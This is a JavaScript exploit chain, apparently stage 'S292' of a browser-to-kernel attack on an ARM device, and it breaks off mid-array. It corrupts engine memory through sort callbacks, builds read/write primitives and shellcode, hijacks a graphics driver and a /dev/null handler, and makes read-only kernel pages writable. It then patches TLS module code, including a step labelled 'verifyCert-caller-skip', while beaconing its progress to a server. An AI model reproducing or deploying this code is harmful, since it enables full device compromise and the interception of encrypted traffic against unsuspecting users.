
var out=document.getElementById("out");
var STAGE_ID="S292";
var STAGE_OK=false; var RETRY_N=0; try{ var rm=String(location.search||"").match(/[?&]r=(\d+)/); if(rm) RETRY_N=parseInt(rm[1],10)||0; }catch(e){}
function beacon(s){try{var x=new XMLHttpRequest();x.open("GET","/b?e="+encodeURIComponent(s)+"&t="+(new Date().getTime()),false);x.send(null);return;}catch(e){} try{(new Image()).src="/b?e="+encodeURIComponent(s)+"&t="+(new Date().getTime());}catch(e){}}
function log(s){try{out.innerHTML+=s+"\n";}catch(e){} beacon(s);}
function h4(n){var s=(n>>>0).toString(16);while(s.length<4)s="0"+s;return s;}
function hx8(n){var s=(n>>>0).toString(16);while(s.length<8)s="0"+s;return s;}
var PI=Math.PI;
function mk64(){var a=[];for(var j=0;j<64;j++)a[j]=PI;return a;}
var MIN=Number.MIN_VALUE;
log("S292_LOADED");
try {
  var strings=new Array(60); for(var si=0;si<60;si++) strings[si]="";
  var safety=new Array(100); for(var sj=0;sj<100;sj++) safety[sj]=null;
  var A=[]; for(var i=0;i<64;i++) A[i]=1000+i;
  var C=[]; C[0]=1; C[9999]=12345;
  var D=[]; D[0]=1; D[7999]=7;
  var M=[]; M[0]=D; for(var mi=1;mi<64;mi++) M[mi]=C;
  var LK=8;
  var leakLens=[]; var leakTmpls=[];
  for(var ll=100;ll<=520;ll+=2){
    var lt=new Array(ll); for(var lj=0;lj<ll;lj++) lt[lj]="\u0000";
    leakLens.push(ll); leakTmpls.push(lt);
  }
  var spr=new Array(leakLens.length*LK);
  var mfirst=true;
  M.sort(function(x,y){
    if(mfirst){
      mfirst=false; M[512]=2000000;
      var pp=0; for(var lt2=0;lt2<leakTmpls.length;lt2++){ for(var kk=0;kk<LK;kk++) spr[pp++]=leakTmpls[lt2].join(""); }
    }
    if(x===D && y!==D) return -1;
    if(y===D && x!==D) return 1;
    return 0;
  });
  var found=-1;
  for(var si2=0;si2<spr.length && found<0;si2++){ var st=spr[si2]; if(st && st.charCodeAt(12)!==0) found=si2; }
  log("S292_LEAK_FOUND "+found);
  if(found>=0){
    var s0=spr[found];
    var D_addr=(s0.charCodeAt(12)|(s0.charCodeAt(13)<<16))>>>0;
    var C_addr=(s0.charCodeAt(16)|(s0.charCodeAt(17)<<16))>>>0;
    log("S292_ADDR0 D=0x"+D_addr.toString(16)+" C=0x"+C_addr.toString(16));
    var V0=100*MIN; A[0]=V0; A[1]=0;
    var A_S=0; var first=true;
    A.sort(function(x,y){
      if(first){ first=false; A.splice(0,3); }
      var rx=3, ry=3;
      if(x===V0) rx=0; else if(x===0) rx=1; else if(typeof x==="number" && x>1e-320 && x<1e-300){ rx=2; if(A_S===0) A_S=Math.round(x/MIN); }
      if(y===V0) ry=0; else if(y===0) ry=1; else if(typeof y==="number" && y>1e-320 && y<1e-300){ ry=2; if(A_S===0) A_S=Math.round(y/MIN); }
      if(rx!==ry) return rx-ry;
      if(typeof x==="number" && typeof y==="number") return x-y;
      return 0;
    });
    log("S292_S1 AS=0x"+A_S.toString(16)+" Alen="+A.length+" A0="+String(A[0]));
    if(A_S!==0){
      var bits=new Array(140); for(var bi=0;bi<140;bi++) bits[bi]=0;
      function set32(off,val){ val=val>>>0; bits[off>>1]=val&0xffff; bits[(off>>1)+1]=(val>>>16)&0xffff; }
      set32(0,(C_addr+0x2c)>>>0); set32(4,1); set32(8,0); set32(0xc,1); set32(0x10,0);
      var chars=new Array(140); for(var ci=0;ci<140;ci++) chars[ci]=String.fromCharCode(bits[ci]);
      var zc="\u0000"; var mapLens=[]; var mapTmpls=[];
      for(var ml=150;ml<=360;ml+=1){ var mt=new Array(ml); for(var mj=0;mj<ml;mj++) mt[mj]=(mj<140?chars[mj]:zc); mapLens.push(ml); mapTmpls.push(mt); }
      var mapK=4; var mapSpray=new Array(mapLens.length*mapK);
      A[300]=12345;
      var mp=0; for(var mt2=0;mt2<mapTmpls.length;mt2++){ for(var mk=0;mk<mapK;mk++) mapSpray[mp++]=mapTmpls[mt2].join(""); }
      log("S292_SPRAYED n="+mapSpray.length);
      var mapPtrDouble=A_S*MIN;
      var B=[]; for(var bi2=0;bi2<64;bi2++) B[bi2]=2000+bi2;
      B.length=20000; B[0]=mapPtrDouble;
      var firstB=true;
      B.sort(function(x,y){
        if(firstB){ firstB=false; B.splice(0,2); }
        if(x===mapPtrDouble) return -1;
        if(y===mapPtrDouble) return 1;
        if(typeof x==="number" && typeof y==="number") return x-y;
        return 0;
      });
      log("S292_BSORT Blen="+B.length+" B0="+String(B[0]));
      function bitsToDouble(lo,hi){
        lo=lo>>>0; hi=hi>>>0;
        var neg=(hi&0x80000000)?true:false; var exp=(hi>>>20)&0x7ff; var mantHi=hi&0xfffff;
        if(exp===0){ var mv=(mantHi*4294967296+lo)*MIN; return neg?-mv:mv; }
        var m2=mantHi*4294967296+lo; var frac=1+m2/4503599627370496; var vv=frac*Math.pow(2,exp-1023); return neg?-vv:vv;
      }
      function bitsOf(x){
        if(x===0){ return (1/x===-Infinity)?[0,0x80000000]:[0,0]; }
        var sign=(x<0)?0x80000000:0; var a=(x<0)?-x:x;
        if(a<2.2250738585072014e-308){ var m=Math.round(a/MIN); var lo=m%4294967296; var hi=sign+Math.floor(m/4294967296); return [lo>>>0,hi>>>0]; }
        var e=Math.floor(Math.log(a)/Math.LN2); var pw=Math.pow(2,e);
        while(a>=pw*2){ e++; pw*=2; } while(a<pw){ e--; pw/=2; }
        var frac=a/pw-1; var m2=Math.round(frac*4503599627370496);
        if(m2>=4503599627370496){ m2-=4503599627370496; e++; }
        var hiM=Math.floor(m2/4294967296); var lo2=m2%4294967296; var exp=e+1023; var hi2=sign+((exp&0x7ff)*1048576)+(hiM&1048575); return [lo2>>>0,hi2>>>0];
      }
      function readRaw(T,maxi){
        for(var ii=0;ii<maxi;ii++){ var PP=(T-0x18-8*ii)>>>0; B[15000]=PP*MIN; var RV=C[ii]; if(RV!==undefined){ var bb=(typeof RV==="number" && isFinite(RV) && RV===RV)?bitsOf(RV):[0,0]; return [ii,bb[0],bb[1]]; } }
        return null;
      }
      function findIdx(T,maxi){
        for(var ii=0;ii<maxi;ii++){ var PP=(T-0x18-8*ii)>>>0; B[15000]=PP*MIN; var RV=C[ii]; if(RV!==undefined) return ii; }
        return -1;
      }
      function writeQ(T,lo,hi){
        var idx=findIdx(T,400);
        if(idx<0) return -1;
        var PP=(T-0x18-8*idx)>>>0;
        B[15000]=PP*MIN;
        C[idx]=bitsToDouble(lo,hi);
        return idx;
      }
      function encMovW(rd,imm,top){
        var base=top?0xE3400000:0xE3000000;
        return (base + (((imm>>>12)&0xf)*65536) + ((rd&0xf)*4096) + (imm&0xfff))>>>0;
      }
      var rC=readRaw(C_addr,400);
      var rD=readRaw(D_addr,400);
      log("S292_COBJ vt=0x"+(rC?hx8(rC[1]):"nil")+" st=0x"+(rC?hx8(rC[2]):"nil"));
      log("S292_DOBJ vt=0x"+(rD?hx8(rD[1]):"nil")+" st=0x"+(rD?hx8(rD[2]):"nil"));
      if(rC && rD && rC[1]===0xd4b724 && rD[1]===0xd4b724){
        var vlC=readRaw((C_addr+0x2c)>>>0,400);
        var vlD=readRaw((D_addr+0x2c)>>>0,400);
        var vC=vlC?vlC[1]:-1, vD=vlD?vlD[1]:-1;
        var vlOK=false;
        if(vC===15000 && vD>=4000 && vD<15000){ vlOK=true; }
        else if(vD===15000 && vC>=4000 && vC<15000){
          var ta=D_addr; D_addr=C_addr; C_addr=ta;
          var tr=rD; rD=rC; rC=tr;
          var tv=vC; vC=vD; vD=tv; vlOK=true;
          log("S292_SWAPPED");
        }
        log("S292_VL C="+vC+" D="+vD+" ok="+vlOK);
        log("S292_HTTPS_TRIGGER_START");
        try {
          var txhr=new XMLHttpRequest();
          txhr.open("GET","https://192.168.1.75:8443/probe?t="+(new Date().getTime()),false);
          txhr.send(null);
          log("S292_HTTPS_XHR_OK status="+txhr.status);
        } catch(e) { log("S292_HTTPS_XHR_ERR "+e); }
        log("S292_HTTPS_TRIGGER_DONE");
        var structC=rC[2]>>>0; var structD=rD[2]>>>0;
        var rg=readRaw(0x39de94,400);
        var rp=readRaw(0x6542fc,400);
        var rDB=readRaw((D_addr+0x34)>>>0,400);
        var DBUF=rDB?rDB[1]:0;
        var rh=DBUF?readRaw(DBUF,400):null;
        var rs=DBUF?readRaw((DBUF+8)>>>0,400):null;
        var oC8lo=0, oC8hi=0, oD8lo=0, oD8hi=0, oVLhi=0;
        log("S292_ORIG zeroed");
        var V = DBUF?(((DBUF+0x4000)&0xfffff000)>>>0):0;
        var STR = DBUF?((DBUF+0x6000)>>>0):0;
        var RES = DBUF?((DBUF+0x8000)>>>0):0;
        var PBUF = DBUF?(((DBUF+0x10000)&0xfffff000)>>>0):0;
        var allocEnd = 0x18 + vD*8;
        var inAlloc = (DBUF!==0 && V>DBUF && ((V-DBUF)+0x1000)<= allocEnd && (((V-DBUF-0x18)%8)===0) && ((STR-DBUF)+0x200)<=allocEnd && (((STR-DBUF-0x18)%8)===0) && ((RES-DBUF)+0x5800)<=allocEnd && (((RES-DBUF-0x18)%8)===0) && PBUF>DBUF && ((PBUF-DBUF)+0x3000)<=allocEnd && (((PBUF-DBUF-0x18)%8)===0) && (0x16000 <= allocEnd));
        log("S292_RG "+(rg?hx8(rg[1])+","+hx8(rg[2]):"nil")+" RP="+(rp?hx8(rp[1])+","+hx8(rp[2]):"nil")+" DBUF=0x"+hx8(DBUF)+" hdr="+(rh?hx8(rh[1])+","+hx8(rh[2]):"nil")+" sp="+(rs?hx8(rs[1])+","+hx8(rs[2]):"nil")+" V=0x"+hx8(V)+" STR=0x"+hx8(STR)+" RES=0x"+hx8(RES)+" in="+inAlloc);
        if(vlOK && rg && rp && rg[1]===0x6800b510 && rg[2]===0x688a6901 && rp[1]===0x41f0e92d && rp[2]===0x181cf24f && inAlloc && rs && rs[1]===0){
          var P=((V+0x40)>>>0);
          var SHELL=((V+0x80)>>>0);
          var STUB=((DBUF+0x12000)>>>0);
          var V2=((C_addr-0x50)>>>0);
          log("S292_LAY V=0x"+V.toString(16)+" P=0x"+P.toString(16)+" SHELL=0x"+SHELL.toString(16)+" V2=0x"+V2.toString(16));
          var code=[];
          function emit(w){ code.push(w>>>0); }
          function loadReg(rd,val){ emit(encMovW(rd,val&0xffff,false)); emit(encMovW(rd,(val>>>16)&0xffff,true)); }
          function movs(rd,imm){ emit(0xE3A00000 | (rd<<12) | (imm&0xff)); }
          function mov(rd,rm){ emit(0xE1A00000 | (rd<<12) | rm); }
          function strr(rt,rn,imm){ emit(0xE5800000 | (rn<<16) | (rt<<12) | imm); }
          function ldrr(rt,rn,imm){ emit(0xE5900000 | (rn<<16) | (rt<<12) | imm); }
          function sysc(n){ movs(12,n); emit(0xEF000000); }
          function bneTo(placeIdx,targetIdx){ var off=targetIdx-(placeIdx+2); code[placeIdx]=(0x1A000000 | (off & 0xffffff))>>>0; }
          function condTo(cond,placeIdx,targetIdx){ var off=targetIdx-(placeIdx+2); code[placeIdx]=(cond | (off & 0xffffff))>>>0; }
          var PTH={};
          PTH['/dev/graphics/driver']=0;
          PTH['/dev/filemap']=24;
          PTH['/dev/root']=40;
          PTH['/dev/system']=56;
          var TARGETS=[
            ['GRAPHICS','/dev/graphics/driver',3,0x9000],
          ];
          emit(0xE92D4FF0);
          emit(0xE1A0A00D);
          emit(0xE3CDD007);
          loadReg(5,RES);
          movs(6,0);
          var HOBJ=((DBUF+0x9000)>>>0);
          var MEMDESC=((DBUF+0x9200)>>>0);
          var FORGED=((DBUF+0x9600)>>>0);
          var ENTEROUT=((DBUF+0x9800)>>>0);
          var MEMOUT=((DBUF+0x9900)>>>0);
          var SRC=((DBUF+0x9a00)>>>0);
          var MPTR_OUT=((DBUF+0xa000)>>>0);
          var MPTR_OUT2=((DBUF+0xa100)>>>0);
          var NAMES_OUT=((DBUF+0xc000)>>>0);
          var DIR_SCRATCH=((DBUF+0xd000)>>>0);
          var DST=((DBUF+0xb000)>>>0);
          var SCR2=((DBUF+0x13000)>>>0);
          var RAW2=((DBUF+0x14000)>>>0);
          function zeroWords(addr,n){
            loadReg(4,addr); loadReg(3,n);
            var zz=code.length;
            emit(0xE5846000); emit(0xE2844004); emit(0xE2533001);
            var bp=code.length; emit(0x1A000000); bneTo(bp,zz);
          }
          function copyWordsToSafe(srcAddr,dstAddr,n){
            loadReg(4,srcAddr); loadReg(9,dstAddr); loadReg(3,n);
            var cc=code.length;
            emit(0xE5940000); emit(0xE2844004);
            strr(0,9,0); strr(6,9,4);
            emit(0xE2899008); emit(0xE2533001);
            var bp=code.length; emit(0x1A000000); bneTo(bp,cc);
          }
          function copyRawWords(srcAddr,dstAddr,n){
            loadReg(4,srcAddr); loadReg(9,dstAddr); loadReg(3,n);
            var cc=code.length;
            emit(0xE5940000); emit(0xE2844004);
            strr(0,9,0);
            emit(0xE2899004); emit(0xE2533001);
            var bp=code.length; emit(0x1A000000); bneTo(bp,cc);
          }
          zeroWords(RES,80);
          zeroWords(HOBJ,8);
          zeroWords(MEMDESC,8);
          zeroWords(DST,16);
          zeroWords(FORGED,8);
          zeroWords(SRC,8);
          zeroWords(SCR2,32);
          zeroWords(RAW2,256);
          zeroWords((DBUF+0x15000)>>>0,1024);
          // driver_enter
          movs(0,0); loadReg(1,HOBJ); loadReg(9,0x1a69ed); emit(0xE12FFF39);
          strr(0,5,0); strr(6,5,4);
          copyWordsToSafe(HOBJ,ENTEROUT,8);
          ldrr(0,5,0); emit(0xE3500000);
          var skipAll=code.length; emit(0x1A000000);
          loadReg(4,HOBJ); ldrr(8,4,8);
          // device_start
          mov(0,8); movs(1,0); loadReg(9,0x1a6ad3); emit(0xE12FFF39);
          strr(0,5,8); strr(6,5,12);
          emit(0xE3500000);
          var skipAlloc=code.length; emit(0x1A000000);
          // alloc
          mov(0,8); movs(1,0); loadReg(2,0x1000); loadReg(3,MEMDESC);
          loadReg(9,0x1a7401); emit(0xE12FFF39);
          strr(0,5,16); strr(6,5,20);
          emit(0xE3500000);
          var skipMem=code.length; emit(0x1A000000);
          copyWordsToSafe(MEMDESC,MEMOUT,8);
          copyRawWords(MEMDESC,FORGED,8);
          loadReg(4,FORGED); loadReg(0,0xffffffff); strr(0,4,8);
          // read original word at marker1 0x4be2bd78 and save at RES slot4
          zeroWords(DST,4);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be2bd78); emit(0xE0422000);
          loadReg(0,FORGED); loadReg(1,DST); movs(3,4);
          loadReg(9,0x1a77cd); emit(0xE12FFF39);
          strr(0,5,3*8); strr(6,5,3*8+4);
          loadReg(4,DST); ldrr(0,4,0); strr(0,5,4*8); strr(6,5,4*8+4);
          // read original word at marker2 0x4be2bd7c and save at RES slot6
          zeroWords(DST,4);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be2bd7c); emit(0xE0422000);
          loadReg(0,FORGED); loadReg(1,DST); movs(3,4);
          loadReg(9,0x1a77cd); emit(0xE12FFF39);
          strr(0,5,5*8); strr(6,5,5*8+4);
          loadReg(4,DST); ldrr(0,4,0); strr(0,5,6*8); strr(6,5,6*8+4);
          // read original /dev/null read slot at 0x4be375fc
          zeroWords(DST,4);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be375fc); emit(0xE0422000);
          loadReg(0,FORGED); loadReg(1,DST); movs(3,4);
          loadReg(9,0x1a77cd); emit(0xE12FFF39);
          strr(0,5,7*8); strr(6,5,7*8+4);
          loadReg(4,DST); ldrr(0,4,0); strr(0,5,8*8); strr(6,5,8*8+4);
          // patch /dev/null read slot to kernel scanner at V+0xC00
          loadReg(4,SRC); loadReg(0,STUB); strr(0,4,0);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be375fc); emit(0xE0422000); mov(1,2);
          loadReg(0,FORGED); loadReg(2,SRC); movs(3,4);
          loadReg(9,0x1a7851); emit(0xE12FFF39);
          strr(0,5,9*8); strr(6,5,9*8+4);
          // readback patched slot
          zeroWords(DST,4);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be375fc); emit(0xE0422000);
          loadReg(0,FORGED); loadReg(1,DST); movs(3,4);
          loadReg(9,0x1a77cd); emit(0xE12FFF39);
          strr(0,5,10*8); strr(6,5,10*8+4);
          copyWordsToSafe(DST,MPTR_OUT,1);
          // trigger scan through /dev/null read
          loadReg(0,STR); movs(1,1); movs(2,0); sysc(0x5f);
          strr(0,5,11*8); strr(6,5,11*8+4);
          ldrr(0,5,11*8); loadReg(1,DST); loadReg(2,0x40); sysc(0x48);
          strr(0,5,12*8); strr(6,5,12*8+4);
          ldrr(0,5,11*8); sysc(0x5a);
          strr(0,5,13*8); strr(6,5,13*8+4);
          // read NVS result at marker1 0x4be2bd78
          zeroWords(DST,4);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be2bd78); emit(0xE0422000);
          loadReg(0,FORGED); loadReg(1,DST); movs(3,4);
          loadReg(9,0x1a77cd); emit(0xE12FFF39);
          strr(0,5,14*8); strr(6,5,14*8+4);
          copyWordsToSafe(DST,(DBUF+0xa100)>>>0,1);
          // read self-test result at marker2 0x4be2bd7c
          zeroWords(DST,4);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be2bd7c); emit(0xE0422000);
          loadReg(0,FORGED); loadReg(1,DST); movs(3,4);
          loadReg(9,0x1a77cd); emit(0xE12FFF39);
          strr(0,5,15*8); strr(6,5,15*8+4);
          copyWordsToSafe(DST,(DBUF+0xa200)>>>0,1);
          // restore marker1 from RES slot4
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be2bd78); emit(0xE0422000); mov(1,2);
          loadReg(0,FORGED); loadReg(2,(RES+4*8)>>>0); movs(3,4);
          loadReg(9,0x1a7851); emit(0xE12FFF39);
          strr(0,5,16*8); strr(6,5,16*8+4);
          // restore marker2 from RES slot6
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be2bd7c); emit(0xE0422000); mov(1,2);
          loadReg(0,FORGED); loadReg(2,(RES+6*8)>>>0); movs(3,4);
          loadReg(9,0x1a7851); emit(0xE12FFF39);
          strr(0,5,17*8); strr(6,5,17*8+4);
          // restore /dev/null read slot 0x4a1fa945
          loadReg(4,SRC); loadReg(0,0x4a1fa945); strr(0,4,0);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be375fc); emit(0xE0422000); mov(1,2);
          loadReg(0,FORGED); loadReg(2,SRC); movs(3,4);
          loadReg(9,0x1a7851); emit(0xE12FFF39);
          strr(0,5,18*8); strr(6,5,18*8+4);
          // readback restored slot
          zeroWords(DST,4);
          loadReg(4,MEMDESC); ldrr(0,4,0);
          loadReg(2,0x4be375fc); emit(0xE0422000);
          loadReg(0,FORGED); loadReg(1,DST); movs(3,4);
          loadReg(9,0x1a77cd); emit(0xE12FFF39);
          strr(0,5,19*8); strr(6,5,19*8+4);
          copyWordsToSafe(DST,(DBUF+0xa300)>>>0,1);
          // reopen /dev/null baseline
          loadReg(0,STR); movs(1,1); movs(2,0); sysc(0x5f);
          strr(0,5,20*8); strr(6,5,20*8+4);
          ldrr(0,5,20*8); loadReg(1,DST); loadReg(2,0x40); sysc(0x48);
          strr(0,5,21*8); strr(6,5,21*8+4);
          ldrr(0,5,20*8); sysc(0x5a);
          strr(0,5,22*8); strr(6,5,22*8+4);
          var cleanupIdx=code.length;
          bneTo(skipAll,cleanupIdx);
          bneTo(skipAlloc,cleanupIdx);
          bneTo(skipMem,cleanupIdx);
          zeroWords(HOBJ,8);
          zeroWords(MEMDESC,8);
          zeroWords(DST,64);
          zeroWords(FORGED,8);
          zeroWords(SRC,8);
          zeroWords(SCR2,32);
          zeroWords(RAW2,256);
          zeroWords(STR,128);
          // restore C/D object cells to avoid GC crashes
          loadReg(0,C_addr); loadReg(1,0xd4b724); emit(0xE5801000);
          loadReg(0,(C_addr+0x08)>>>0); loadReg(1,oC8lo>>>0); emit(0xE5801000); loadReg(1,oC8hi>>>0); emit(0xE5801004);
          loadReg(0,D_addr); loadReg(1,0xd4b724); emit(0xE5801000);
          loadReg(0,(D_addr+0x08)>>>0); loadReg(1,oD8lo>>>0); emit(0xE5801000); loadReg(1,oD8hi>>>0); emit(0xE5801004);
          loadReg(0,(C_addr+0x2c)>>>0); loadReg(1,12000); emit(0xE5801000);
          movs(0,0);
          emit(0xE1A0D00A); // restore SP from r10
          emit(0xE8BD8FF0);
          if(code.length&1) emit(0xE1A00000);
          B[15000]=(DBUF*MIN);
          function writeDB(T,lo,hi){ var idx=(T - DBUF - 0x18)/8; C[idx]=bitsToDouble(lo,hi); }
          writeDB((V+0x10)>>>0,P,0x1000);
          writeDB((V+0x48)>>>0,0x6542fd,0);
          writeDB((V+0x58)>>>0,0x39de95,0);
          var shellBase=(V+0x80)>>>0;
          var wsN=0;
          for(var qi=0;qi<code.length/2;qi++){ writeDB((shellBase+qi*8)>>>0,code[qi*2],code[qi*2+1]); wsN++; }

          // patch module pages after temporarily making their 1MB sections writable, then restore RO
          var OUT=((DBUF+0x10000)>>>0);
          var sc=[];
          function scEmit(w){ sc.push(w>>>0); }
          function scReg(rd,val){ scEmit(encMovW(rd,val&0xffff,false)); scEmit(encMovW(rd,(val>>>16)&0xffff,true)); }
          function scMovs(rd,imm){ scEmit(0xE3A00000 | (rd<<12) | (imm&0xff)); }
          function scStr(rt,rn,imm){ scEmit(0xE5800000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scStrb(rt,rn,imm){ scEmit(0xE5C00000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scLdrb(rt,rn,imm){ scEmit(0xE5D00000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scLdr(rt,rn,imm){ scEmit(0xE5900000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scAdd(rd,rn,imm){
            if(imm>=0 && imm<0x100){ scEmit(0xE2800000 | (rn<<16) | (rd<<12) | imm); }
            else { scReg(12,imm); scEmit(0xE0800000 | (rn<<16) | (rd<<12) | 12); }
          }
          function scSubs(rd,rn,imm){ scEmit(0xE2500000 | (rn<<16) | (rd<<12) | (imm&0xfff)); }
          function scCmpImm(rn,imm){ scEmit(0xE3500000 | (rn<<16) | (imm&0xff)); }
          function scBranch(idx,target,cond){ var off=target-(idx+2); sc[idx]=(cond | (off & 0xffffff))>>>0; }
          function scLsr(rd,rn,imm){ scEmit(0xE1A00000 | (rd<<12) | (imm<<7) | 0x20 | rn); }
          function scLsl(rd,rn,imm){ scEmit(0xE1A00000 | (rd<<12) | (imm<<7) | rn); }
          function scAndImm(rd,rn,imm8){ scEmit(0xE2000000 | (rn<<16) | (rd<<12) | (imm8&0xff)); }
          function scAndReg(rd,rn,rm){ scEmit(0xE0000000 | (rn<<16) | (rd<<12) | rm); }
          function scOrrReg(rd,rn,rm){ scEmit(0xE1800000 | (rn<<16) | (rd<<12) | rm); }
          function scAddReg(rd,rn,rm){ scEmit(0xE0800000 | (rn<<16) | (rd<<12) | rm); }
          function writeAt(addr,off,val){
            scReg(4,addr); scMovs(1,val); scStrb(1,4,off);
          }
          function writeSeq(addr,bytes){
            scReg(4,addr);
            for(var i=0;i<bytes.length;i++){ scMovs(1,bytes[i]); scStrb(1,4,i); }
          }
          function emitTlbFlush(){
            scMovs(0,0);
            scEmit(0xEE080F17); // TLBIALL
            scEmit(0xF57FF04F); // DSB
            scEmit(0xF57FF06F); // ISB
          }
          function descAddrToR5(idx4){
            scReg(5,idx4);
            scAddReg(5,10,5);
          }
          function setSectionWritable(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,5,0);
            scStr(6,11,outSlot);
            scReg(8,0xFFFF73FF);
            scAndReg(7,6,8);
            scReg(9,0x00000C00);
            scOrrReg(7,7,9);
            scStr(7,5,0);
          }
          function restoreSection(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,11,outSlot);
            scStr(6,5,0);
          }
          scEmit(0xE92D4FF0);
          var aborts=[];
          function addAbortBranch(cond){ aborts.push([sc.length,cond]); scEmit(0x00000000); }
          scReg(11,OUT);
          scReg(4,OUT); scMovs(0,0); scReg(3,0x400);
          var zlp=sc.length;
          scStr(0,4,0); scAdd(4,4,4); scSubs(3,3,1);
          var zbp=sc.length; scEmit(0x1A000000); scBranch(zbp,zlp,0x1A000000);
          // status slot
          scMovs(0,0); scStr(0,11,0x70);
          // TTBR0 -> r10 aligned 16K
          scEmit(0xEE120F10);
          scLsr(10,0,14); scLsl(10,10,14);
          scStr(10,11,0x40);
          // check self L1 descriptor writable (bit15==0 and AP[1:0]!=0)
          scLsr(5,10,20); scLsl(5,5,2); scAddReg(5,10,5);
          scLdr(6,5,0); scStr(6,11,0x48);
          scLsr(7,6,15); scAndImm(7,7,1); scCmpImm(7,0);
          addAbortBranch(0x1A000000); // bne abort
          scLsr(7,6,10); scAndImm(7,7,3); scCmpImm(7,0);
          addAbortBranch(0x0A000000); // beq abort
          // M1 ECDHE-RSA/ECDSA staging using scanned P7/SD/D1/CH/P8 bases
          var P7B=@@P7@@, P6B=@@P6@@, SDA=@@SD@@, D1B=@@D1@@, CHB=@@CH@@, P8B=@@P8@@, P5B=@@P5@@, P2B=@@P2@@;
          function hxb(s){
            var a=[]; for(var hi=0;hi<s.length;hi+=2){ a.push(parseInt(s.substr(hi,2),16)); } return a;
          }
          var GP=[0xdd,0x2d,0x05,0x10,0x00,0x78,0x03,0x1b];
          for(var gi=0;gi<48;gi++){ GP.push(0xcc); }
          var CH_EXT=hxb("6714de9c5842a004a2fcfa4042d924217a0805415071402308054150714042d924057a08054150714042d924037a08054150714023dee94042d908054150714042dea540240d0805415071402406080541507140240408054150714026010400000805415071402603040000080541507140240a080541507140240408054150714024020805415071402417080541507140240b08054150714024020805415071402cdee94023dee9a25bfa");
          var CH_SKE=hxb("4001360001cd4001360001cd4001360001cd40013600014f39a50258404201480002b9041dcf28c81506040f2c02593fb90422cf434206046335035f07a2c903");
          var P8_CKE=hxb("0e6707c004224eb9011ccf0601eb4b01574124100138000241230805416a713896083fde5858a24800b9041dcf28c81506040f2c0258b90420cf4206040d300259430404862f016707c2042223080e2acf39583f425f0a430404742f01230404753202583893094142a7dee9a20a004142a708054150714142013200023f41de751fcccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc");
          var P7_KEX=hxb("dd6d1b700037722627c0ffff9405242fa11d37722623c0ffff9405242fa1103772263c0000009405242fa1033772010c0002c2010a1b");
          var P5_CHK_ENTRY=hxb("0ea2affc");
          var P5_CHK_BODY=hxb("3fa74f23503a39990f3f3aaf723894032c18780301a1ef2318");
          var SEGS=[
            [((CHB+0x2eb)>>>0), hxb("a24405")],
            [((CHB+0x7e7)>>>0), CH_SKE],
            [((CHB+0x830)>>>0), CH_EXT],
            [((P7B+0x4)>>>0), [0x3c,0x00,0xda,0x00]],
            [((P7B+0x1bf)>>>0), [0x3c,0x00,0x2a,0x00]],
            [((P7B+0x1eb)>>>0), [0x41,0x24,0x20,0xde,0x59,0x41,0x28,0xbc,0x15,0xde,0x55,0x41,0x1b]],
            [((P7B+0x5ad)>>>0), GP],
            [((P7B+0x264)>>>0), [0x17]],
            [((P7B+0x265)>>>0), P7_KEX],
            [((P7B+0x24)>>>0), [0xbc,0x00]],
            [((P7B+0x1df)>>>0), [0x0c,0x00]],
            [((P8B+0x99b)>>>0), [0x8c]],
            [((P8B+0x2fb)>>>0), [0x03]],
            [((P8B+0x2fc)>>>0), P8_CKE],
            [((SDA+0x08)>>>0), hxb("2fc000002bc0000027c0000023c00000")],
            [((D1B+0xaac)>>>0), hxb("060024d85348413235360000070024d84543323536523100")],
            [((P5B+0x2c0)>>>0), [0x0e,0x1f]],
            [((P5B+0x61f)>>>0), P5_CHK_ENTRY],
            [((P5B+0x2d0)>>>0), P5_CHK_BODY]
          ];
          // M2 V7 patches (Stage A dormant: GCM not advertised) applied after M1 SEGS
          var M2_SEGS=[
            [((P7B+0x26)>>>0), hxb("4128cc30de41412404de65412402de454123de51412410de49412410de4da2e600")], // routing:gcm_params code 0x6e96
            [((P7B+0x47)>>>0), hxb("4072252fc0910b4072252bc09104a28a00a2cdff")], // routing:cave1 code 0x6eb7
            [((P7B+0x5b)>>>0), hxb("4072252fc0910b4072252bc09104a28101a27401")], // routing:cave2 code 0x6ecb
            [((P7B+0x24)>>>0), hxb("2300")], // switch-default code 0x6e94
            [((P7B+0x1df)>>>0), hxb("7cfe")], // switch-default code 0x704f
            [((P2B+0x891)>>>0), hxb("40de302404943140b90303cf3f6300dec0930641de0ca10441de1006038f0802de8d403f6300dec0930641de1ca10441de20de89a28cfd40de10a2b6fc")], // connstate:write-cave code 0x2701
            [((P2B+0x8ce)>>>0), hxb("40de302404943140b90303cf3f6300dec0930641de10a10441de0c06038f0802de91403f6300dec0930641de20a10441de1cde89a23bfc40de10a263fb")], // connstate:read-cave code 0x273e
            [((P2B+0x57f)>>>0), hxb("a21103")], // connstate:write-tramp code 0x23ef
            [((P2B+0x469)>>>0), hxb("a26404")], // connstate:read-tramp code 0x22d9
            [((CHB+0x703)>>>0), hxb("cdcdcdcc")], // verifyCert-caller-skip code 0x3573
